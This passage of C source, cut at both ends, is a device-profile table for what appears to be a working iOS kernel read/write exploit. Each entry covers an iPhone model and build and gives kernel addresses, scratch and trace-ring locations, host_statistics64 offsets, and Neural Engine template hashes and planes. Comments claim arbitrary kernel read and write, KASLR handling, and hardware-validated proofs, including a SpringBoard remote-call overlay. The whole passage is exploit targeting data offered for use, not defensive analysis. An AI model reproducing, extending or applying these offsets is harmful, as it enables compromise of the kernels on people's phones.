        // Read from the same table.  Slot 7 (0xfffffff00ace81e0, count 4)
        // holds the backing pointer 0xfffffff00ad758ec; slot 2
        // (0xfffffff00ace8118, count 12) holds 0xfffffff00ad757f0.  The
        // kernel slot select at 0xfffffff00a1f0b1c maps flavor 3 -> slot 7
        // (count > 3), flavor 5 -> slot 2 (count > 0xb), flavor 4 -> slot 1,
        // and 0xfffffff00a1f0d04 computes 0xfffffff00ace80c8 + slot*0x28.
        .bulkReadControlBase = 0xfffffff00ace81e0ULL,
        .bulkReadDataBase = 0xfffffff00ad758ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00ace8118ULL,
        .bulkReadAckDataBase = 0xfffffff00ad757f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // H11 read path: the enclosing consumer frame preserves x27 at
        // planes 235/236 and x19 at 251/252, as in the 24B156 H11 rows.
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        // AppleH11ANEInterface initializeANESoCConfig maps the DeviceTree
        // ane-type 144 to field +0x90 = 6 (arch string "h15"), the value
        // published as ANEDevicePropertyANECPUSubType.  The same switch gives
        // 3 for ane-type 8 (the A13 rows) and 11 for ane-type 0x310 (the
        // iPhone19,x rows).  The h15 ANE firmware name in this IPSW agrees.
        .hwxCPUSubtype = 6,
        // Subtype 6 has no native carrier: templateNamed: admits only
        // subtype 7 or the profile subtype, so read_h12_template (subtype
        // 3) is rejected.  The generic subtype-7 read carrier is retargeted
        // to 6 and its layout resolves for planes 235/236/251/252.
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        // Sink planes as in the 24B156 H11 rows; the subtype-7 carrier is
        // retargeted to 6.
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        // H11 bind walk: AppleH11ANEInterface 0xfffffff008974bac does
        // ldp x8, x9, [x21, #0x160] (vector base/limit) and reloads the
        // pair at 0xfffffff008974bec; the count at procedure+0xa0 is
        // pinned and loaded at 0xfffffff008974bf0.
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        .identifier = "iphone16,1-24A446",
        .machine = "iPhone16,1",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO | KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead | KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO | KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving | KRWCapabilityTransientZeroWrite |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x44dc000ULL,
        .traceRingBase = 0xfffffff00b4a6520ULL,
        .traceRingCounter = 0xfffffff00b4be520ULL,
        .scratchBase = 0xfffffff00b4bb520ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a78c000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b2dc0f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00b36a650ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00b2dc1e0ULL,
        .bulkReadDataBase = 0xfffffff00b36a8ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b2dc118ULL,
        .bulkReadAckDataBase = 0xfffffff00b36a7f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 7,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 = "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 = "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 = "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 = "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone16,1-24B156",
        .machine = "iPhone16,1",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x452c000ULL,
        .traceRingBase = 0xfffffff00b4f3130ULL,
        .traceRingCounter = 0xfffffff00b50b130ULL,
        .scratchBase = 0xfffffff00b508130ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00a7d4000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b3280f0ULL,
        .hostVMInfo64DataBase = 0xfffffff00b3b6650ULL,
        .hostVMInfo64Size = 0x1a0,
        // Same-build H16 host-statistics cache offsets, validated on iPhone16,1.
        .bulkReadControlBase = 0xfffffff00b3281e0ULL,
        .bulkReadDataBase = 0xfffffff00b3b68ecULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b328118ULL,
        .bulkReadAckDataBase = 0xfffffff00b3b67f0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 7,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        // H16 populateBindIO reads this range before processing the live bind.
        // IDA resolves its strict index check at 0xfffffff008cbeca8; publish
        // the bounded type-10 sentinel instead of relying on stale scratch.
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        .identifier = "iphone17,1-24A446",
        .machine = "iPhone17,1",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO | KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead | KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO | KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x4994000ULL,
        .traceRingBase = 0xfffffff00b95ca80ULL,
        .traceRingCounter = 0xfffffff00b974a80ULL,
        .scratchBase = 0xfffffff00b971a80ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00ab48000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b708128ULL,
        .hostVMInfo64DataBase = 0xfffffff00b7f6030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00b708218ULL,
        .bulkReadDataBase = 0xfffffff00b7f62ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b708150ULL,
        .bulkReadAckDataBase = 0xfffffff00b7f61d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 9,
        .readTemplate = "read_s9_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 = "87ded250e2962d0ca0831c8c9eb0a189481e6522b9f509feba7fcc4625a0ad91",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 = "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 = "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_s9_h18",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "f47201b1cd41ebaa054c83a67688a7b49670194b7fd34c2721673653a415dd6f",
        .zeroMapCount = 2,
    },
    {
        // iPhone17,3 on 27.0.1.  Every kernel address below comes from the
        // exact 24A446 release kernelcache.  Its H16 ANE driver maps
        // ane-type 0x200 to HWX subtype 9 (h17), and the complete caller
        // chain matches the H18 carrier geometry: x26 at planes 237/238 for
        // reads, x24 at 93/94 for UMAX, and x29 at 105/106 for the bounded
        // zero store.  The read carrier is read_s9_template and the zero
        // carrier is the H18 model retargeted to 9 (zero_s9_h18).
        .identifier = "iphone17,3-24A446",
        .machine = "iPhone17,3",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x4994000ULL,
        .traceRingBase = 0xfffffff00b95ca80ULL,
        .traceRingCounter = 0xfffffff00b974a80ULL,
        // Final page-aligned 0x3000 bytes of the kernel __KLDDATA segment,
        // after __bss.  This is the only writable fileset segment tail on this
        // kernel with at least 0x3000 bytes of unreferenced padding.
        .scratchBase = 0xfffffff00b701000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00ab48000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b708128ULL,
        .hostVMInfo64DataBase = 0xfffffff00b7f6030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00b708218ULL,
        .bulkReadDataBase = 0xfffffff00b7f62ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b708150ULL,
        .bulkReadAckDataBase = 0xfffffff00b7f61d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 9,
        .readTemplate = "read_s9_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "87ded250e2962d0ca0831c8c9eb0a189481e6522b9f509feba7fcc4625a0ad91",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_s9_h18",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "f47201b1cd41ebaa054c83a67688a7b49670194b7fd34c2721673653a415dd6f",
        .zeroMapCount = 2,
    },
    {
        .identifier = "iphone17,5-24A446",
        .machine = "iPhone17,5",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffff00700c000ULL,
        .imageSize = 0x49a0000ULL,
        .traceRingBase = 0xfffffff00b968e80ULL,
        .traceRingCounter = 0xfffffff00b980e80ULL,
        .scratchBase = 0xfffffff00b965000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffff00ab60000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffff00b714128ULL,
        .hostVMInfo64DataBase = 0xfffffff00b802030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffff00b714218ULL,
        .bulkReadDataBase = 0xfffffff00b8022ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffff00b714150ULL,
        .bulkReadAckDataBase = 0xfffffff00b8021d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 9,
        .readTemplate = "read_s9_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "87ded250e2962d0ca0831c8c9eb0a189481e6522b9f509feba7fcc4625a0ad91",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_s9_h18",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "f47201b1cd41ebaa054c83a67688a7b49670194b7fd34c2721673653a415dd6f",
        .zeroMapCount = 2,
    },
    {
        // iPhone 17 Pro (iPhone18,1) on 27.0.1.  The address fields below
        // are derived from the exact 24A446 fileset kernelcache. Runtime
        // validation on stock hardware confirmed KASLR, composed
        // zero+UMAX writes, selected BootKC reads through host_statistics64,
        // acknowledged bulk I/O, and exact restoration.
        .identifier = "iphone18,1-24A446-kaslr",
        .machine = "iPhone18,1",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49b8000ULL,
        .traceRingBase = 0xfffffe000b980ee0ULL,
        .traceRingCounter = 0xfffffe000b998ee0ULL,
        // The final 0x3000-byte trace-ring window ends at traceRingCounter and
        // matches the writable scratch placement used by other profiles.
        .scratchBase = 0xfffffe000b995ee0ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab44000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b714128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b815030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b714218ULL,
        .bulkReadDataBase = 0xfffffe000b8152ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b714150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8151d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // Exact-build H16 stack geometry: saved x26 supplies the read result,
        // saved x24 supplies UMAX, and saved x29 supplies the zero store.
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 10,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        // iPhone 17 Pro Max (iPhone18,2) on 27.0.1.  Derived 2026-12-26
        // from the exact iPhone18,2/24A446 kernelcache (Apple CDN IPSW,
        // kernelcache.release.v54); its decompressed SHA-256 is identical
        // to the runtime-validated iPhone18,1/24A446 kernelcache, so every
        // address/geometry field matches that row.  Runtime-validated
        // on iPhone18,2 hardware 2026-12-26 (KRW PROOF PASS).
        .identifier = "iphone18,2-24A446-kaslr",
        .machine = "iPhone18,2",
        .build = "24A446",
        .capabilities = KRWCapabilityBootKCRead |
            KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO |
            KRWCapabilityExactRelayRestore |
            KRWCapabilityTransientZeroWrite |
            KRWCapabilityArbitraryMappedRead |
            KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO |
            KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x49b8000ULL,
        .traceRingBase = 0xfffffe000b980ee0ULL,
        .traceRingCounter = 0xfffffe000b998ee0ULL,
        // The final 0x3000-byte trace-ring window ends at traceRingCounter and
        // matches the writable scratch placement used by other profiles.
        .scratchBase = 0xfffffe000b995ee0ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab44000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b714128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b815030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b714218ULL,
        .bulkReadDataBase = 0xfffffe000b8152ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b714150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8151d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        // Exact-build H16 stack geometry: saved x26 supplies the read result,
        // saved x24 supplies UMAX, and saved x29 supplies the zero store.
        .readPostObjectLinkOffset = 0x2710,
        .readSinkLowPlane = 237,
        .readSinkHighPlane = 238,
        .hwxCPUSubtype = 10,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 93,
        .writeHighPlane = 94,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_h18_template",
        .zeroTemplateSize = 81920,
        .zeroTemplateSHA256 =
            "c12e9328a4a7a0c16a402ad9a9706ba77c3a480853ebaab8f4db116c8747b83d",
        .zeroMapCount = 2,
    },
    {
        // Exact iPhone18,2 / 24B156 kernelcache profile. KASLR, mapped
        // read/write/restore, acknowledged bulk I/O, and the SpringBoard
        // RemoteCall overlay passed on physical hardware. See the profile
        // evidence record for the one-run validation and cleanup limits.
        .identifier = "iphone18,2-24B156",
        .machine = "iPhone18,2",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO | KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead | KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO | KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving | KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4a14000ULL,
        .traceRingBase = 0xfffffe000b9d9af0ULL,
        .traceRingCounter = 0xfffffe000b9f1af0ULL,
        .scratchBase = 0xfffffe000ba1d000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ab94000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b76c128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b86d030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b76c218ULL,
        .bulkReadDataBase = 0xfffffe000b86d2ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b76c150ULL,
        .bulkReadAckDataBase = 0xfffffe000b86d1d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 10,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        // iPhone 17 (iPhone18,3) on iOS 27.2 / 24B119. Addresses were derived
        // from the exact 24B119 fileset kernelcache (SHA-256
        // 0046b5a3fd54e79640a5afdce942e16530f5883b8d11399dbac5c27fb4ed5ac9).
        // ANE geometry matches the runtime-validated iPhone18,1 / 24B156
        // profile (subtype 10, read planes 235/236, write planes 91/92,
        // post-object link offset 0), so the proven H18 carrier set is used.
        // Runtime-validated on iPhone18,3 / 24B119: standard proof and
        // acknowledged bulk probe passed.
        .identifier = "iphone18,3-24B119",
        .machine = "iPhone18,3",
        .build = "24B119",
        .capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO | KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead | KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO | KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving | KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4a88000ULL,
        .traceRingBase = 0xfffffe000ba4ddf0ULL,
        .traceRingCounter = 0xfffffe000ba65df0ULL,
        .scratchBase = 0xfffffe000ba91000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ac08000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b7e0128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b8e1030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b7e0218ULL,
        .bulkReadDataBase = 0xfffffe000b8e12ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b7e0150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8e11d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0x0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 10,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
            "e42142a4703dc6f575eda8ce3b3044a77a4b35b51b22a731455c3585d188e280",
        .writeLowPlane = 91,
        .writeHighPlane = 92,
        .exactBindVectorOffset = 0x160,
        .exactWriteTemplate = "write_exact6_template",
        .exactWriteTemplateSize = 81920,
        .exactWriteTemplateSHA256 =
            "8c176a4379c7c7ad30558ba5452c3f1f573f7b3bb430ddff48ae14a08cc8b636",
        .zeroTemplate = "zero_template",
        .zeroTemplateSize = 65536,
        .zeroTemplateSHA256 =
            "2b75edc7f48c90260ede274c2934d835d4e3f9b918fd11e82a9aca9c5af44d63",
        .zeroMapCount = 1,
    },
    {
        // Exact iPhone18,3 / 24B156 kernelcache profile. KASLR, mapped
        // read/write/restore, acknowledged bulk I/O, and the SpringBoard
        // RemoteCall overlay passed on physical hardware.
        .identifier = "iphone18,3-24B156",
        .machine = "iPhone18,3",
        .build = "24B156",
        .capabilities = KRWCapabilityBootKCRead | KRWCapabilityBootKCWrite |
            KRWCapabilityUnalignedBufferIO | KRWCapabilityExactRelayRestore |
            KRWCapabilityArbitraryMappedRead | KRWCapabilityArbitraryMappedWrite |
            KRWCapabilityCrossQwordIO | KRWCapabilityCrossPageIO |
            KRWCapabilityNeighborPreserving | KRWCapabilityNoTargetZero |
            KRWCapabilityPersistentLifecycle,
        .staticKernelBase = 0xfffffe000700c000ULL,
        .imageSize = 0x4a88000ULL,
        .traceRingBase = 0xfffffe000ba4ddf0ULL,
        .traceRingCounter = 0xfffffe000ba65df0ULL,
        .scratchBase = 0xfffffe000ba91000ULL,
        .scratchSize = 0x3000ULL,
        .textExecBase = 0xfffffe000ac08000ULL,
        .textExecProbeSize = 0x100000ULL,
        .hostVMInfo64ControlBase = 0xfffffe000b7e0128ULL,
        .hostVMInfo64DataBase = 0xfffffe000b8e1030ULL,
        .hostVMInfo64Size = 0x1a0,
        .bulkReadControlBase = 0xfffffe000b7e0218ULL,
        .bulkReadDataBase = 0xfffffe000b8e12ccULL,
        .bulkReadFlavor = 3,
        .bulkReadCount = 4,
        .bulkReadAckControlBase = 0xfffffe000b7e0150ULL,
        .bulkReadAckDataBase = 0xfffffe000b8e11d0ULL,
        .bulkReadAckFlavor = 5,
        .bulkReadAckCount = 12,
        .readPostObjectLinkOffset = 0,
        .readSinkLowPlane = 235,
        .readSinkHighPlane = 236,
        .hwxCPUSubtype = 10,
        .readTemplate = "read_template",
        .readTemplateSize = 65536,
        .readTemplateSHA256 =
            "40105d616b233d7cc629b5ab58f213d419ae00c2840d3d5771ce337b08cb1e24",
        .writeTemplate = "write_max_template",
        .writeTemplateSize = 81920,
        .writeTemplateSHA256 =
